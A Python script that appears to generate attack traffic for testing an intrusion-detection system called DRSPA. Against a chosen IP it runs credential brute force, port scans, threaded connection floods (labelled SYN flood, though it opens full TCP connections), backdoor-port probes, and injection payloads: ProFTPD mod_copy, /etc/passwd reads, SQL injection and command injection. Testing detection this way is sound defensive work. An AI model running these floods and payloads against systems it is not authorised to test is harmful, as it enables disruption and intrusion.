#!/usr/bin/env python3
"""
Attack Simulator for DRSPA Testing
===================================
Standalone script to simulate various attacks against a target IP.
Run this from a different machine to test if DRSPA detects the attacks.

Usage:
    python3 attack_simulator.py <target_ip> [options]

Examples:
    python3 attack_simulator.py 10.0.0.50 --port 22 --attack brute
    python3 attack_simulator.py 10.0.0.50 --attack portscan
    python3 attack_simulator.py 10.0.0.50 --attack all
"""

import socket
import argparse
import time
import random
import sys
import threading
from concurrent.futures import ThreadPoolExecutor

# Colors for terminal output
class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    RESET = '\033[0m'
    BOLD = '\033[1m'

def banner():
    print(f"""{Colors.RED}
    ╔═══════════════════════════════════════════════════════════╗
    ║     ⚠️  ATTACK SIMULATOR FOR DRSPA TESTING ⚠️              ║
    ║                                                           ║
    ║  WARNING: For authorized testing only!                    ║
    ║  Do NOT use against systems you don't own.                ║
    ╚═══════════════════════════════════════════════════════════╝
    {Colors.RESET}""")

def log_attack(attack_type, msg):
    """Log attack activity."""
    timestamp = time.strftime("%H:%M:%S")
    print(f"{Colors.YELLOW}[{timestamp}]{Colors.RESET} {Colors.RED}[{attack_type}]{Colors.RESET} {msg}")

def log_success(msg):
    print(f"{Colors.GREEN}[+]{Colors.RESET} {msg}")

def log_info(msg):
    print(f"{Colors.BLUE}[*]{Colors.RESET} {msg}")

def log_error(msg):
    print(f"{Colors.RED}[!]{Colors.RESET} {msg}")


# ============== ATTACK FUNCTIONS ==============

def brute_force_attack(target_ip, port, attempts=20, delay=0.2):
    """
    Simulate brute force attack - rapid connections to auth port.
    DRSPA should detect: BRUTE_FORCE_THRESHOLD connections in BRUTE_FORCE_WINDOW
    """
    log_info(f"Starting BRUTE FORCE attack on {target_ip}:{port}")
    log_info(f"Sending {attempts} rapid connection attempts...")
    
    success_count = 0
    for i in range(attempts):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            sock.connect((target_ip, port))
            
            # Send fake auth data based on port
            if port == 21:  # FTP
                sock.recv(1024)
                sock.send(b"USER admin\r\n")
                sock.recv(1024)
                sock.send(b"PASS password123\r\n")
            elif port == 22:  # SSH
                sock.send(b"SSH-2.0-OpenSSH_7.9\r\n")
            elif port == 23:  # Telnet
                sock.send(b"admin\r\npassword123\r\n")
            elif port == 80 or port == 8080:  # HTTP
                sock.send(b"GET /admin HTTP/1.1\r\nHost: target\r\nAuthorization: Basic YWRtaW46cGFzc3dvcmQ=\r\n\r\n")
            else:
                sock.send(b"AUTH\r\n")
            
            sock.close()
            success_count += 1
            log_attack("BRUTE", f"Attempt {i+1}/{attempts} - Connection successful")
        except socket.timeout:
            log_attack("BRUTE", f"Attempt {i+1}/{attempts} - Timeout")
        except ConnectionRefusedError:
            log_attack("BRUTE", f"Attempt {i+1}/{attempts} - Connection refused")
        except Exception as e:
            log_attack("BRUTE", f"Attempt {i+1}/{attempts} - Error: {e}")
        
        time.sleep(delay)
    
    log_success(f"Brute force complete: {success_count}/{attempts} connections succeeded")
    return success_count


def port_scan_attack(target_ip, port_range=(1, 1024), delay=0.05):
    """
    Simulate port scanning - hit many different ports rapidly.
    DRSPA should detect: PORT_SCAN_THRESHOLD ports in PORT_SCAN_WINDOW
    """
    start_port, end_port = port_range
    log_info(f"Starting PORT SCAN attack on {target_ip}")
    log_info(f"Scanning ports {start_port}-{end_port}...")
    
    open_ports = []
    scanned = 0
    
    for port in range(start_port, end_port + 1):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            result = sock.connect_ex((target_ip, port))
            sock.close()
            
            scanned += 1
            if result == 0:
                open_ports.append(port)
                log_attack("SCAN", f"Port {port} - OPEN")
            
            if scanned % 100 == 0:
                log_info(f"Scanned {scanned} ports...")
                
        except Exception:
            pass
        
        time.sleep(delay)
    
    log_success(f"Port scan complete: {len(open_ports)} open ports found")
    if open_ports:
        log_info(f"Open ports: {open_ports}")
    return open_ports


def syn_flood_attack(target_ip, port, duration=10, threads=5):
    """
    Simulate SYN flood - many rapid SYN packets.
    DRSPA should detect: SYN_FLOOD_THRESHOLD SYNs in SYN_FLOOD_WINDOW
    """
    log_info(f"Starting SYN FLOOD attack on {target_ip}:{port}")
    log_info(f"Duration: {duration}s, Threads: {threads}")
    
    stop_flag = threading.Event()
    connection_count = [0]
    
    def flood_worker():
        while not stop_flag.is_set():
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.1)
                sock.connect_ex((target_ip, port))
                sock.close()
                connection_count[0] += 1
            except:
                pass
    
    # Start flood threads
    threads_list = []
    for _ in range(threads):
        t = threading.Thread(target=flood_worker, daemon=True)
        t.start()
        threads_list.append(t)
    
    # Run for duration
    start_time = time.time()
    while time.time() - start_time < duration:
        elapsed = int(time.time() - start_time)
        rate = connection_count[0] / max(elapsed, 1)
        log_attack("FLOOD", f"Time: {elapsed}s | Connections: {connection_count[0]} | Rate: {rate:.1f}/s")
        time.sleep(1)
    
    stop_flag.set()
    log_success(f"SYN flood complete: {connection_count[0]} connections in {duration}s")
    return connection_count[0]


def exploit_signature_attack(target_ip, port):
    """
    Send known exploit signatures that DRSPA should detect.
    Works best on unencrypted ports (21, 23, 80).
    """
    log_info(f"Starting EXPLOIT SIGNATURE attack on {target_ip}:{port}")
    
    # Exploit payloads for different services
    exploits = {
        21: [  # FTP exploits
            (b"SITE CPFR /etc/passwd\r\n", "ProFTPD mod_copy (CVE-2015-3306)"),
            (b"SITE CPTO /tmp/pwned\r\n", "ProFTPD mod_copy (CVE-2015-3306)"),
            (b"USER anonymous\r\n", "Anonymous FTP login"),
        ],
        23: [  # Telnet exploits
            (b"busybox cat /etc/passwd\r\n", "BusyBox command injection"),
            (b"/bin/sh -c 'id'\r\n", "Shell injection"),
            (b"enable\r\n", "Privilege escalation"),
        ],
        80: [  # HTTP exploits
            (b"GET /../../etc/passwd HTTP/1.1\r\nHost: x\r\n\r\n", "Path traversal"),
            (b"GET /search?q=' OR '1'='1 HTTP/1.1\r\nHost: x\r\n\r\n", "SQL injection"),
            (b"GET /page?cmd=cat+/etc/passwd HTTP/1.1\r\nHost: x\r\n\r\n", "Command injection"),
            (b"GET /test<script>alert(1)</script> HTTP/1.1\r\nHost: x\r\n\r\n", "XSS attempt"),
            (b"GET /admin?union+select+1,2,3 HTTP/1.1\r\nHost: x\r\n\r\n", "SQL UNION injection"),
        ],
        8080: [  # Alternative HTTP
            (b"GET /../../etc/passwd HTTP/1.1\r\nHost: x\r\n\r\n", "Path traversal"),
            (b"GET /api?id=' OR 1=1-- HTTP/1.1\r\nHost: x\r\n\r\n", "SQL injection"),
        ],
    }
    
    # Get exploits for this port, or use generic
    port_exploits = exploits.get(port, [
        (b"' OR '1'='1\r\n", "Generic SQL injection"),
        (b"../../../etc/passwd\r\n", "Generic path traversal"),
        (b"; cat /etc/passwd\r\n", "Generic command injection"),
    ])
    
    sent_count = 0
    for payload, name in port_exploits:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            sock.connect((target_ip, port))
            
            # For FTP, receive banner first
            if port == 21:
                sock.recv(1024)
            
            sock.send(payload)
            log_attack("EXPLOIT", f"Sent: {name}")
            
            try:
                response = sock.recv(1024)
                if response:
                    log_info(f"Response: {response[:100]}")
            except:
                pass
            
            sock.close()
            sent_count += 1
            time.sleep(0.5)
            
        except ConnectionRefusedError:
            log_error(f"Connection refused for: {name}")
        except socket.timeout:
            log_error(f"Timeout for: {name}")
        except Exception as e:
            log_error(f"Error sending {name}: {e}")
    
    log_success(f"Exploit signatures sent: {sent_count}/{len(port_exploits)}")
    return sent_count


def suspicious_port_probe(target_ip):
    """
    Probe suspicious/backdoor ports that DRSPA monitors.
    """
    log_info(f"Starting SUSPICIOUS PORT probe on {target_ip}")
    
    suspicious_ports = {
        4444: "Metasploit default",
        5555: "Android ADB",
        6666: "IRC backdoor",
        6667: "IRC backdoor",
        31337: "Elite backdoor",
        12345: "NetBus",
        27374: "SubSeven",
        1337: "Common backdoor",
        8888: "Alternative HTTP/Backdoor",
        9999: "Alternative backdoor",
    }
    
    found = []
    for port, desc in suspicious_ports.items():
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(1)
            result = sock.connect_ex((target_ip, port))
            sock.close()
            
            status = "OPEN" if result == 0 else "closed"
            if result == 0:
                found.append(port)
            log_attack("PROBE", f"Port {port} ({desc}): {status}")
            
        except Exception as e:
            log_attack("PROBE", f"Port {port} ({desc}): error")
        
        time.sleep(0.1)
    
    log_success(f"Suspicious port probe complete: {len(found)} open")
    return found


def connection_flood(target_ip, port, connections=100, hold_time=5):
    """
    Open many simultaneous connections (DDoS simulation).
    DRSPA should detect: DDOS_CONN_THRESHOLD connections from different sources.
    """
    log_info(f"Starting CONNECTION FLOOD on {target_ip}:{port}")
    log_info(f"Opening {connections} connections, holding for {hold_time}s...")
    
    sockets = []
    for i in range(connections):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            sock.connect((target_ip, port))
            sockets.append(sock)
            
            if (i + 1) % 10 == 0:
                log_attack("FLOOD", f"Opened {i+1}/{connections} connections")
        except Exception as e:
            pass
    
    log_info(f"Holding {len(sockets)} connections for {hold_time}s...")
    time.sleep(hold_time)
    
    # Close all
    for sock in sockets:
        try:
            sock.close()
        except:
            pass
    
    log_success(f"Connection flood complete: {len(sockets)} connections held")
    return len(sockets)


def run_all_attacks(target_ip, port):
    """Run all attack types."""
    log_info("Running ALL attack types...")
    print()
    
    results = {}
    
    # 1. Port scan (quick, first 100 ports)
    print(f"\n{Colors.BOLD}{'='*60}{Colors.RESET}")
    print(f"{Colors.BOLD}[1/6] PORT SCAN{Colors.RESET}")
    print(f"{'='*60}")
    results['portscan'] = port_scan_attack(target_ip, (1, 100), delay=0.02)
    time.sleep(2)
    
    # 2. Brute force
    print(f"\n{Colors.BOLD}{'='*60}{Colors.RESET}")
    print(f"{Colors.BOLD}[2/6] BRUTE FORCE{Colors.RESET}")
    print(f"{'='*60}")
    results['brute'] = brute_force_attack(target_ip, port, attempts=15, delay=0.1)
    time.sleep(2)
    
    # 3. SYN flood
    print(f"\n{Colors.BOLD}{'='*60}{Colors.RESET}")
    print(f"{Colors.BOLD}[3/6] SYN FLOOD{Colors.RESET}")
    print(f"{'='*60}")
    results['synflood'] = syn_flood_attack(target_ip, port, duration=5, threads=3)
    time.sleep(2)
    
    # 4. Exploit signatures
    print(f"\n{Colors.BOLD}{'='*60}{Colors.RESET}")
    print(f"{Colors.BOLD}[4/6] EXPLOIT SIGNATURES{Colors.RESET}")
    print(f"{'='*60}")
    results['exploit'] = exploit_signature_attack(target_ip, port)
    time.sleep(2)
    
    # 5. Suspicious port probe
    print(f"\n{Colors.BOLD}{'='*60}{Colors.RESET}")
    print(f"{Colors.BOLD}[5/6] SUSPICIOUS PORT PROBE{Colors.RESET}")
    print(f"{'='*60}")
    results['suspicious'] = suspicious_port_probe(target_ip)
    time.sleep(2)
    
    # 6. Connection flood
    print(f"\n{Colors.BOLD}{'='*60}{Colors.RESET}")
    print(f"{Colors.BOLD}[6/6] CONNECTION FLOOD{Colors.RESET}")
    print(f"{'='*60}")
    results['connflood'] = connection_flood(target_ip, port, connections=50, hold_time=3)
    
    # Summary
    print(f"\n{Colors.BOLD}{'='*60}{Colors.RESET}")
    print(f"{Colors.BOLD}ATTACK SUMMARY{Colors.RESET}")
    print(f"{'='*60}")
    print(f"Target: {target_ip}:{port}")
    print(f"Port Scan: Found {len(results['portscan'])} open ports")
    print(f"Brute Force: {results['brute']} connections")
    print(f"SYN Flood: {results['synflood']} packets")
    print(f"Exploit Signatures: {results['exploit']} sent")
    print(f"Suspicious Ports: {len(results['suspicious'])} open")
    print(f"Connection Flood: {results['connflood']} held")
    print(f"{'='*60}")
    print(f"\n{Colors.GREEN}Check DRSPA dashboard to see if attacks were detected!{Colors.RESET}")
    print(f"Run: net.drspa_dashboard() or net.drspa_status()")
    
    return results


def main():
    parser = argparse.ArgumentParser(
        description="Attack Simulator for DRSPA Testing",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Attack Types:
  brute       - Rapid authentication attempts (brute force)
  portscan    - Scan multiple ports quickly
  synflood    - SYN flood attack simulation
  exploit     - Send known exploit signatures
  suspicious  - Probe suspicious/backdoor ports
  connflood   - Open many simultaneous connections
  all         - Run all attack types

Examples:
  %(prog)s 10.0.0.50 --attack brute --port 22
  %(prog)s 10.0.0.50 --attack portscan
  %(prog)s 10.0.0.50 --attack exploit --port 80
  %(prog)s 10.0.0.50 --attack all --port 21
        """
    )
    
    parser.add_argument("target", help="Target IP address")
    parser.add_argument("-p", "--port", type=int, default=22, help="Target port (default: 22)")
    parser.add_argument("-a", "--attack", 
                       choices=["brute", "portscan", "synflood", "exploit", "suspicious", "connflood", "all"],
                       default="all", help="Attack type (default: all)")
    parser.add_argument("--attempts", type=int, default=20, help="Number of attempts for brute force")
    parser.add_argument("--duration", type=int, default=10, help="Duration for flood attacks (seconds)")
    parser.add_argument("--threads", type=int, default=5, help="Number of threads for flood attacks")
    
    args = parser.parse_args()
    
    banner()
    
    log_info(f"Target: {args.target}:{args.port}")
    log_info(f"Attack: {args.attack}")
    print()
    
    # Confirm before attacking
    confirm = input(f"{Colors.YELLOW}[?] Proceed with attack simulation? (y/n): {Colors.RESET}")
    if confirm.lower() != 'y':
        log_info("Aborted.")
        return
    
    print()
    
    if args.attack == "brute":
        brute_force_attack(args.target, args.port, args.attempts)
    elif args.attack == "portscan":
        port_scan_attack(args.target, (1, 1024))
    elif args.attack == "synflood":
        syn_flood_attack(args.target, args.port, args.duration, args.threads)
    elif args.attack == "exploit":
        exploit_signature_attack(args.target, args.port)
    elif args.attack == "suspicious":
        suspicious_port_probe(args.target)
    elif args.attack == "connflood":
        connection_flood(args.target, args.port)
    elif args.attack == "all":
        run_all_attacks(args.target, args.port)
    
    print(f"\n{Colors.GREEN}[✓] Attack simulation complete!{Colors.RESET}")
    print(f"{Colors.CYAN}[*] Now check DRSPA on the target system:{Colors.RESET}")
    print(f"    net.drspa_dashboard()")
    print(f"    net.drspa_status()")
    print(f"    net.drspa_exploits('<device>')")


if __name__ == "__main__":
    main()
